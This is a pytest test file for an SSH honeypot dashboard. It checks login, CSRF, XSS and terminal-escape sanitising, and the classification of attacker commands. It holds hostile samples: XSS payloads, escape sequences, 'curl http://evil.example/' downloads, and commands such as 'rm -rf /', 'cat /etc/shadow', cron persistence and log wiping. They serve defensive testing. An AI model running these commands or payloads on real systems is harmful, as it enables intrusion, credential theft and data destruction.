"""Access control, stored XSS, terminal escapes, reports, retention."""

import html
import json
import re
import time
from dataclasses import replace
from html.parser import HTMLParser

import pytest
from starlette.testclient import TestClient

from ssh_ai_honeypot.analysis import PATTERNS, TACTICS, TECHNIQUES, analyse, as_terminal
from ssh_ai_honeypot.config import ConfigError
from ssh_ai_honeypot.dashboard import i18n
from ssh_ai_honeypot.dashboard.app import Dashboard, check_exposure
from ssh_ai_honeypot.dashboard.auth import check_password, hash_password
from ssh_ai_honeypot.demo import seed
from ssh_ai_honeypot.sanitize import code_span, defang, replay_text, visible
from ssh_ai_honeypot.store import Store

PASSWORD = "test only password"
XSS = "\"'><script>alert(1)</script><img src=x onerror=alert(2)>{{7*7331}}</pre></title>javascript:alert(3)"
ESCAPES = "\x1b]0;owned\x07\x1b]52;c;aGk=\x07\x1b[2J\x1b[31mred\x1b[0m\x9b31m\u202egnp.exe\x00"
KNOWN_TAGS = set(
    """html head meta title link script body a header svg path nav div form input
button main h1 h2 h3 h4 article small p dl dt dd section ul li ol code span table thead tbody tr th td i rect
circle label select option details summary pre br strong text line footer""".split()
)
PAGES = [
    "/",
    "/sessions",
    "/sessions/evil01",
    "/journeys",
    "/campaigns",
    "/trends",
    "/credentials",
    "/experiment",
    "/decoy",
    "/answers",
    "/sandbox",
    "/director",
    "/data",
]


@pytest.fixture
def client(settings, store):
    dashboard = Dashboard(settings, store, PASSWORD)
    client = TestClient(dashboard.app, base_url="http://127.0.0.1:8787", follow_redirects=False)
    client.dashboard = dashboard
    return client


@pytest.fixture
def signed(client):
    assert client.post("/login", data={"user": "admin", "password": PASSWORD}).status_code == 303
    return client


def token(client) -> str:
    return re.search(r'name="csrf" value="([^"]+)"', client.get("/data").text)[1]


def poison(store, sid="evil01", text=XSS + ESCAPES, ended=True):
    """Put hostile text in every field a visitor controls."""
    geo = {"country": text, "city": text, "lat": 1.0, "lon": 1.0}
    store.open_session(sid, "203.0.113.9", 4242, geo)
    store.update_session(sid, client=text, hassh=text, username=text, mode="shell")
    store.add_auth(sid, "password", text, text, None, True)
    store.add_auth(sid, "publickey", text, None, text, False)
    store.add_command(sid, "shell", "curl http://evil.example/" + text, 1, "local", 1.0, text)
    store.add_command(sid, "shell", text, 0, "model", 1.0, text)
    store.add_answer(sid, text, "model", text, 1, 1, (1, 1, 1), 0.1, text)
    store.add_event(sid, "url", "http://evil.example/" + text, text)
    store.add_event(sid, "tunnel", text)
    store.add_event(sid, "crontab", text)
    store.add_decision(sid, "proposal", text, False, text, text)
    store.add_frames(sid, [(0.1, "o", text)])
    if ended:
        store.update_session(sid, ended=time.time())


# --- access


def test_everything_needs_a_login(client, store):
    poison(store)
    for path in [*PAGES, "/sessions/evil01/report.json", "/sessions/evil01/report.md", "/nope"]:
        response = client.get(path)
        assert response.status_code == 303 and response.headers["location"] == "/login", path
    for path in ("/api/live", "/api/sessions/evil01/story", "/api/sessions/evil01/frames"):
        assert client.get(path).status_code == 401
    for path in ("/data", "/sessions/evil01/delete", "/logout"):
        assert client.post(path, data={"action": "purge"}).status_code == 303
    assert store.one("SELECT COUNT(*) AS n FROM sessions")["n"] == 1
    for path in ("/static/../app.py", "/static/%2e%2e/app.py", "/static/..%5capp.py"):
        assert "Dashboard" not in client.get(path).text


def test_login(client):
    assert client.post("/login", data={"user": "admin", "password": "no"}).status_code == 401
    assert client.post("/login", data={"user": "root", "password": PASSWORD}).status_code == 401
    good = client.post("/login", data={"user": "admin", "password": PASSWORD})
    cookie = good.headers["set-cookie"].lower()
    assert good.status_code == 303 and "httponly" in cookie and "samesite=strict" in cookie
    assert client.get("/").status_code == 200


def test_password_guessing_is_slowed(client):
    for _ in range(5):
        client.post("/login", data={"user": "admin", "password": "no"})
    assert client.post("/login", data={"user": "admin", "password": PASSWORD}).status_code == 429


def test_password_hash():
    stored = hash_password("abc")
    assert check_password("abc", stored) and not check_password("abd", stored)
    assert not check_password("abc", "") and not check_password("", "garbage") and "$" not in stored


def test_csrf_and_foreign_origins(signed, store):
    poison(store)
    url = "/sessions/evil01/delete"
    assert signed.post(url).status_code == 403
    assert signed.post(url, data={"csrf": "x"}).status_code == 403
    good = {"csrf": token(signed)}
    for headers in ({"origin": "http://evil.example"}, {"origin": "null"}, {"sec-fetch-site": "cross-site"}):  # fmt: skip
        assert signed.post(url, data=good, headers=headers).status_code == 403
    assert store.one("SELECT COUNT(*) AS n FROM sessions")["n"] == 1
    same = {"origin": "http://127.0.0.1:8787", "sec-fetch-site": "same-origin"}
    assert signed.post(url, data=good, headers=same).status_code == 303
    assert store.one("SELECT COUNT(*) AS n FROM sessions")["n"] == 0


def test_dns_rebinding(signed):
    for host in ("evil.example", "127.0.0.1.evil.example", "", "[", "169.254.1.1"):
        assert signed.get("/", headers={"host": host}).status_code == 421


def test_browser_accepts_our_own_forms(signed):
    """With "no-referrer", browsers send "Origin: null" and every form would be refused."""
    assert signed.get("/").headers["referrer-policy"] == "same-origin"


def test_logout(signed):
    signed.post("/logout", data={"csrf": token(signed)})
    assert signed.get("/").status_code == 303


def test_open_redirect(signed):
    csrf = token(signed)
    for back in ("//evil.example", "https://evil.example", "/\\evil.example"):
        response = signed.post("/language", data={"csrf": csrf, "back": back, "lang": "en"})
        assert response.headers["location"] == "/"
    assert "Watch" in signed.get("/").text


def test_remote_exposure_needs_an_explicit_choice(settings):
    check_exposure(settings)
    with pytest.raises(ConfigError):
        check_exposure(replace(settings, dash_host="0.0.0.0"))
    with pytest.raises(ConfigError):
        check_exposure(replace(settings, dash_host="0.0.0.0", dash_allow_remote=True))
    check_exposure(replace(settings, dash_host="0.0.0.0", dash_allow_remote=True, dash_password_hash="x"))  # fmt: skip


# --- hostile content


class Tags(HTMLParser):
    """What a browser would build from the page."""

    def __init__(self, html):
        super().__init__()
        self.found: list[tuple[str, dict]] = []
        self.feed(html)

    def handle_starttag(self, tag, attrs):
        self.found.append((tag, dict(attrs)))


def assert_inert(page: str):
    tags = Tags(page).found
    assert {t for t, _ in tags} <= KNOWN_TAGS, {t for t, _ in tags} - KNOWN_TAGS
    for tag, attrs in tags:
        assert not [a for a in attrs if a.startswith("on") or a in ("style", "srcdoc")], attrs
        for name in ("href", "src", "action"):
            assert attrs.get(name, "/").startswith(("/", "#")), (
                attrs
            )  # no link leaves the dashboard
            assert not attrs.get(name, "/").startswith("//")
        if tag == "script":
            assert attrs == {"src": "/static/app.js", "defer": None}
    assert "51317" not in page  # no template injection
    assert not re.search("[\x00-\x08\x0b-\x1f\x7f-\x9f\u202e]", page)


@pytest.mark.parametrize("ended", [True, False])
def test_stored_xss_and_escapes_on_every_page(signed, store, ended):
    poison(store, ended=ended)
    for path in [*PAGES, "/sessions?q=" + XSS.replace("#", ""), "/data?done=" + XSS, "/" + XSS]:
        response = signed.get(path)
        assert response.status_code in (200, 404), path
        assert_inert(response.text)
        csp = response.headers["content-security-policy"]
        assert "default-src 'none'" in csp and "unsafe" not in csp
    page = signed.get("/sessions/evil01").text
    assert "&lt;script&gt;" in page and "&lt;ESC&gt;]0;owned" in page and "&lt;U+202E&gt;" in page


def test_json_apis_are_clean_and_not_sniffable(signed, store):
    poison(store, ended=False)
    for path in ("/api/live", "/api/sessions/evil01/story", "/api/sessions/evil01/frames"):
        response = signed.get(path)
        assert response.headers["content-type"] == "application/json"
        assert response.headers["x-content-type-options"] == "nosniff"
        assert not re.search(r"\\u001b|\\u0000|\u202e|\x1b", response.text)
    frame = signed.get("/api/sessions/evil01/frames").json()["frames"][0][1]
    assert "owned" not in frame and "aGk=" not in frame and "red" in frame and "\f" in frame


def test_the_script_never_builds_html():
    from ssh_ai_honeypot.dashboard.app import HERE

    script = (HERE / "static" / "app.js").read_text("utf-8")
    code = re.sub(r"//.*", "", script)
    for word in (
        "innerHTML",
        "outerHTML",
        "insertAdjacentHTML",
        "document.write",
        "eval(",
        "new Function",
    ):
        assert word not in code
    for template in (HERE / "templates").glob("*.html"):
        text = template.read_text("utf-8")
        assert "|safe" not in text.replace(" ", "") and "autoescape" not in text, template.name


def test_exports(signed, store):
    poison(store)
    md = signed.get("/sessions/evil01/report.md")
    assert "attachment" in md.headers["content-disposition"]
    assert "hxxp://evil[.]example" in md.text and "\x1b" not in md.text and "\u202e" not in md.text
    assert "https://" not in md.text
    data = signed.get("/sessions/evil01/report.json")
    assert data.text.isascii() and data.json()["session"]["ip"] == "203.0.113.9"
    text = as_terminal(analyse(store, "evil01"), i18n.translator("fr"))
    assert not re.search("[\x00-\x08\x0b-\x1f\x7f-\x9f\u202e]", text)


def test_sanitizers():
    assert visible("a\x1b[1mb\x9bc\r\nd\te\r") == "a<ESC>[1mb<9B>c\nd\te<CR>"
    assert (
        replay_text("a\x1b[2Jb\x1b]8;;http://x\x07c\x1bP1$q\x1b\\d\x1b[?25l\b\r\n")
        == "a\fbcd\b\r\n"
    )
    assert replay_text("\x1b]0;never closed") == "" and replay_text("x\x1b") == "x"
    assert defang("https://a.b.example/x.sh") == "hxxps://a[.]b[.]example/x.sh"
    assert defang("192.0.2.1") == "192[.]0[.]2[.]1"
    assert code_span("a``b`c") == "``` a``b`c ```" and "\n" not in code_span("a\nb")


# --- analysis


def report_for(store, *lines, events=()):
    store.open_session("a1", "203.0.113.9", 1)
    store.add_auth("a1", "password", "root", "x", None, True)
    for line in lines:
        store.add_command("a1", "shell", line, 0, "local", 1, "")
    for event in events:
        store.add_event("a1", *event)
    return analyse(store, "a1")


@pytest.mark.parametrize(
    ("lines", "intent", "expected"),
    [
        (["uname -a; id", "cat /proc/cpuinfo"], "recon", {"T1082", "T1033"}),
        (["wget http://x.example/a; chmod +x a; ./a"], "malware", {"T1105", "T1222.002", "T1059.004"}),
        (["echo ssh-rsa AAAA >> ~/.ssh/authorized_keys"], "persistence", {"T1098.004"}),
        (["./xmrig -o stratum+tcp://pool.example:3333"], "mining", {"T1496.001"}),
        (["rm -rf /"], "destruction", {"T1485", "T1070.004"}),
        (["cat /etc/shadow"], "credentials", {"T1003.008"}),
        (["history -c", "rm -rf /var/log/auth.log"], "takeover", {"T1070.003", "T1685.006"}),
        (["crontab -l", "cat /etc/crontab", "ls -la /etc/cron* 2>/dev/null"], "recon", {"T1083"}),
        (["(crontab -l 2>/dev/null; echo '* * * * * x') | crontab -"], "persistence", {"T1053.003"}),
        (["echo '* * * * * root x' >> /etc/cron.d/x"], "persistence", {"T1053.003"}),
        (["cp /tmp/x /etc/cron.hourly/x"], "persistence", {"T1053.003"}),
        (["cat /srv/.env", "mysqldump -h db01 shop"], "database", {"T1552.001"}),
        (["mysql -e 'select * from users'"], "database", set()),
        (["/bin/busybox ECCHI"], "recon", {"T1497.001"}),
        ([], "access", {"T1078.003"}),
    ],
)  # fmt: skip
def test_intent_and_techniques(store, lines, intent, expected):
    report = report_for(store, *lines)
    assert report["intent"] == intent
    assert expected <= {t["id"] for t in report["techniques"]}


def test_harmless_words_do_not_trigger():
    from ssh_ai_honeypot.analysis import techniques_of

    assert techniques_of("echo platform") == set()
    assert techniques_of("crontab -l") == set()
    assert "T1059.004" not in techniques_of("cat pushd.txt")


def test_indicators(store):
    wallet = "4" + "8" + "A" * 93
    report = report_for(
        store,
        f"curl http://evil.example/x.sh; ping 8.8.4.4; ping 10.0.0.1; xmrig -u {wallet}",
        "echo d41d8cd98f00b204e9800998ecf8427e; echo 'ssh-ed25519 " + "A" * 60 + " me@laptop'",
        events=[("tunnel", "smtp.example:25")],
    )
    found = {(i["kind"], i["value"]) for i in report["indicators"]}
    assert {("url", "http://evil.example/x.sh"), ("domain", "evil.example"), ("ip", "8.8.4.4"), ("wallet", wallet), ("tunnel", "smtp.example:25"), ("hash", "d41d8cd98f00b204e9800998ecf8427e")} <= found  # fmt: skip
    assert ("ip", "10.0.0.1") not in found and any(k == "ssh-key" for k, _ in found)


def test_technique_table_is_complete():
    assert {t for t, _ in PATTERNS} <= set(TECHNIQUES)
    assert {tactic for _, tactic in TECHNIQUES.values()} <= set(TACTICS)


def test_patterns_are_fast_on_hostile_input():
    from ssh_ai_honeypot.analysis import indicators, techniques_of

    for text in (
        "rm " * 9000,
        "a" * 9000,
        "cat " * 3000,
        "/" * 9000,
        "sudo " * 3000,
        "1." * 9000,
        "systemctl " * 900,
    ):
        start = time.process_time()
        techniques_of(text)
        indicators({"ip": "x"}, [{"line": text[:4000]}], [])
        assert time.process_time() - start < 1.5, text[:10]


# --- privacy


def test_retention_and_erasure_leave_no_trace(settings, tmp_path):
    store = Store(replace(settings, retention_days=10))
    now = time.time()
    store.open_session("old", "203.0.113.1", 1, started=now - 11 * 86400)
    store.add_auth("old", "password", "root", "SECRET-OLD-PASSWORD", ts=now - 11 * 86400)
    store.open_session("new", "203.0.113.2", 1)
    store.add_command("new", "shell", "SECRET-NEW-COMMAND", 0, "local", 1, "x")
    assert store.purge() == 1
    assert (
        not store.rows("SELECT * FROM auth") and store.one("SELECT id FROM sessions")["id"] == "new"
    )
    assert store.delete_ip("203.0.113.2") == 1 and not store.rows("SELECT * FROM commands")
    store.close()
    raw = b"".join(p.read_bytes() for p in tmp_path.glob("honeypot.db*"))
    assert b"SECRET-OLD" not in raw and b"SECRET-NEW" not in raw and b"203.0.113" not in raw


def test_erase_from_the_page(signed, store):
    poison(store)
    done = signed.post("/data", data={"csrf": token(signed), "action": "ip", "ip": "203.0.113.9"})
    assert done.headers["location"] == "/data?done=1"
    assert not store.rows("SELECT * FROM sessions")


def test_password_and_address_options(settings):
    hashed = Store(replace(settings, store_passwords="hash", anonymize_ip=True), ":memory:")
    hashed.open_session("a", "203.0.113.77", 1)
    hashed.add_auth("a", "password", "root", "hunter2")
    assert hashed.one("SELECT ip FROM sessions")["ip"] == "203.0.113.0"
    assert hashed.one("SELECT password FROM auth")["password"].startswith("sha256:")
    assert hashed.ip("2001:db8:1:2::3") == "2001:db8:1::"
    none = Store(replace(settings, store_passwords="none"), ":memory:")
    none.open_session("a", "203.0.113.77", 1)
    none.add_auth("a", "password", "root", "hunter2")
    assert none.one("SELECT password FROM auth")["password"] is None


# --- demo and language


def test_demo_pages_in_both_languages(signed, store, settings):
    assert seed(store, settings, 25) == 25
    sid = store.one("SELECT session_id AS s FROM commands LIMIT 1")["s"]
    for lang, word in (("en", "Visits"), ("fr", "Visites")):
        signed.post("/language", data={"csrf": token(signed), "lang": lang, "back": "/"})
        for path in [*[p for p in PAGES if "evil" not in p], f"/sessions/{sid}"]:
            page = signed.get(path)
            assert page.status_code == 200 and word in page.text
            assert not re.search(
                r">\s*(?:nav|col|intent|severity|source|stage|data|told|story|why|watch|health|decoy|else|filter)\.[\w.]+\s*<",
                page.text,
            )
    assert store.one("SELECT COUNT(*) AS n FROM sessions WHERE ip NOT LIKE '192.0.2.%' AND ip NOT LIKE '198.51.100.%' AND ip NOT LIKE '203.0.113.%'")["n"] == 0  # fmt: skip
    assert store.delete_demo() == 25


def test_translations_are_complete():
    for key, texts in i18n.TEXT.items():
        assert len(texts) == 2 and all(texts), key
    from ssh_ai_honeypot.dashboard.app import HERE

    used = set()
    for template in (HERE / "templates").glob("*.html"):
        used |= set(re.findall(r"""\bt\(['"]([\w.]+)['"]\)""", template.read_text("utf-8")))
    assert used <= set(i18n.TEXT), used - set(i18n.TEXT)


def test_first_run_tells_what_to_do(signed):
    page = signed.get("/").text
    assert "ssh-ai-honeypot demo" in page and "Le leurre attend son premier visiteur" in page


def test_home_says_who_is_there_and_what_to_look_at(signed, store, settings):
    seed(store, settings, 40)
    page, live = signed.get("/").text, json.loads(signed.get("/api/live").text)
    assert live["rows"] and live["who"] in page and page.count('class="card"') == len(live["rows"])
    assert all(r["screen"] and r["rhythm"].startswith("M") for r in live["rows"])
    found = [s["id"] for s in signed.dashboard.watch()["found"]]
    listed = signed.get("/sessions?only=worth").text
    assert found and listed.count("<li>") == len(
        found
    )  # the same list as the figure of the home page
    assert [listed.index(f"/sessions/{sid}") for sid in found] == sorted(listed.index(f"/sessions/{sid}") for sid in found)  # fmt: skip
    assert f"<strong>{len(found)} visites</strong>" in page
    inside = signed.get("/sessions?only=live").text
    assert inside.count('class="main-cell"') == len(live["rows"])
    assert "<th>Leurre</th>" not in inside  # one decoy only: a column would repeat its name


def test_a_crowd_does_not_fill_the_home_page(signed, store):
    for i in range(60):
        poison(store, f"crowd{i}", text="id", ended=False)
    page, live = signed.get("/").text, signed.get("/api/live").json()
    assert live["who"] == "60 visiteurs" and len(live["rows"]) == 4 and len(live["others"]) == 20
    assert page.count('class="card"') == 4


def test_people_at_the_door_are_not_inside(signed, store):
    poison(store, "in", text="id", ended=False)
    for i in range(3):
        store.open_session(f"door{i}", "203.0.113.50", 1)
        store.add_auth(f"door{i}", "password", "root", "x")
    live, page = signed.get("/api/live").json(), signed.get("/sessions/door1").text
    assert live["who"] == "1 visiteur" and live["door"].startswith("3 autres")
    assert "Essaie encore" in page and "Toujours là" not in page and "sous le compte" not in page
    assert 'id="player"' not in page and "sans entrer" in page


def test_changing_language_keeps_the_filter(signed):
    page = signed.get("/sessions?only=live&q=192").text
    back = html.unescape(re.search(r'name="back" value="([^"]+)"', page)[1])
    assert back == "/sessions?only=live&q=192"
    done = signed.post("/language", data={"csrf": token(signed), "back": back, "lang": "en"})
    assert done.headers["location"] == back


def test_a_question_before_erasing_names_what_goes(signed, store):
    poison(store)
    page = html.unescape(signed.get("/sessions/evil01").text)
    assert "Effacer cette visite de 203.0.113.9 (2 commandes) ? C'est irréversible." in page
    assert "Effacer les 0 visites" not in html.unescape(signed.get("/data").text)


def test_the_state_of_decoys_agrees_with_the_alert(signed, store):
    from ssh_ai_honeypot.collector import add_sensor

    now = time.time()
    for name in ("good01", "off01", "mute01"):
        add_sensor(store, name)
    store.write("UPDATE sensors SET last_seen=?", (now - 60,))
    store.write("UPDATE sensors SET enabled=0, last_seen=? WHERE name='off01'", (now - 9 * 86400,))
    store.open_session("a", "203.0.113.9", 1, sensor="stray01")
    store.open_session("b", "203.0.113.9", 1, sensor="made01", demo=1)
    page = html.unescape(signed.get("/decoy").text)
    assert "<h1>Aucune alerte</h1>" in page and 'class="alarm"' not in page
    for words in ("en service", "désactivé par vous", "jamais déclaré ici", "inventé pour la démo"):
        assert words in page
    store.write("UPDATE sensors SET last_seen=? WHERE name='mute01'", (now - 2 * 86400,))
    page = html.unescape(signed.get("/decoy").text)
    assert "<h1>1 point à voir</h1>" in page and "muet depuis plus d'un jour" in page
    assert page.count('class="alarm"') == 1 and "1 point à voir" in signed.get("/").text


def test_the_decoy_column_appears_with_a_second_decoy(signed, store):
    poison(store, text="id")
    assert "<th>Leurre</th>" not in signed.get("/sessions").text
    store.open_session("b", "203.0.113.9", 1, sensor="files01")
    assert "<th>Leurre</th>" in signed.get("/sessions").text


def test_the_replay_opens_on_the_most_telling_command(signed, store):
    now = time.time()
    store.open_session("a", "203.0.113.9", 1, started=now - 100)
    store.add_auth("a", "password", "root", "x", None, True)
    for i, line in enumerate(("id", "cat /srv/app/.env", "exit")):
        store.add_command("a", "shell", line, 0, "local", 1.0, "", now - 90 + i * 9)
    store.add_frames("a", [(10.0, "o", "$ ")])
    live = signed.get("/sessions/a").text
    store.update_session("a", ended=now)
    page = signed.get("/sessions/a").text
    assert (
        "data-open" not in live and page.count("data-open>") == 1
    )  # live: the present comes first
    assert re.search(r"data-open>cat /srv/app/.env<", page) and "Lire du début" in page


def test_the_story_is_served_live(signed, store):
    poison(store, ended=False)
    told = signed.get("/api/sessions/evil01/story").json()
    assert told["live"] and told["chapters"][0]["title"] == "Arrivée"
    assert signed.get("/api/sessions/nobody/story").status_code == 404
    page = signed.get("/sessions/evil01").text
    assert page.count("<li data-at=") == len(told["chapters"])


def test_theme(signed):
    assert 'data-theme="auto"' in signed.get("/").text  # the system decides until somebody chooses
    signed.post("/language", data={"csrf": token(signed), "back": "/", "theme": "light"})
    assert 'data-theme="light"' in signed.get("/data").text
    signed.post("/language", data={"csrf": token(signed), "back": "/", "theme": '"><script>'})
    assert 'data-theme="light"' in signed.get("/data").text


def luminance(color: str) -> float:
    parts = [int(color[i : i + 2], 16) / 255 for i in (1, 3, 5)]
    r, g, b = (c / 12.92 if c <= 0.04045 else ((c + 0.055) / 1.055) ** 2.4 for c in parts)
    return 0.2126 * r + 0.7152 * g + 0.0722 * b


@pytest.mark.parametrize("theme", [0, 1])
def test_every_text_colour_can_be_read(theme):
    from ssh_ai_honeypot.dashboard.app import HERE

    css = (HERE / "static" / "style.css").read_text("utf-8")
    pairs = re.findall(r"--(\w+): light-dark\((#\w{6}), (#\w{6})\)", css)
    colors = {name: values[theme] for name, *values in pairs}
    for text in ("ink", "soft", "dim", "typed", "alarm"):
        for ground in ("page", "panel", "deep", "raised"):
            a, b = sorted((luminance(colors[text]), luminance(colors[ground])))
            assert (b + 0.05) / (a + 0.05) >= 4.5, (text, ground)


def test_nothing_comes_from_elsewhere():
    from ssh_ai_honeypot.dashboard.app import HERE

    for file in [*(HERE / "static").glob("*.*s*"), *(HERE / "templates").glob("*.html")]:
        text = file.read_text("utf-8").replace("http://www.w3.org/2000/svg", "")
        assert "@import" not in text and not re.search(r"(?:src|href)=.https?:|url\(.?https?:", text), file  # fmt: skip
        assert "style=" not in text or file.suffix == ".js", file
    assert (HERE / "static/fonts/OFL.txt").exists()


def test_demo_dashboard_never_touches_the_real_database(settings, tmp_path, monkeypatch):
    from ssh_ai_honeypot import cli

    chosen = replace(settings, db_path=str(tmp_path / "real.db"))
    made = []
    monkeypatch.setattr("ssh_ai_honeypot.demo.seed_all", lambda st, se: made.append(seed(st, se, 5)))  # fmt: skip
    on = cli.on_demo_data(chosen)
    assert on.db_path == str(tmp_path / "demo.db") and not (tmp_path / "real.db").exists()
    names = {x["name"]: x["enabled"] for x in Store(on).rows("SELECT name, enabled FROM sensors")}
    assert names == {"files01": 1, "web01-ssh": 1, "web01-http": 0}
    cli.on_demo_data(chosen)  # fresh enough: kept as it is
    assert made == [5]
    store = Store(on)
    store.db.execute("UPDATE sessions SET started=started-7200")
    store.db.commit()
    store.open_session("mine", "203.0.113.9", 1, started=1.0)  # not invented: never deleted
    store.close()
    cli.on_demo_data(chosen)
    store = Store(on)
    assert made == [5, 5] and store.one("SELECT COUNT(*) AS n FROM sessions")["n"] == 6
    store.close()
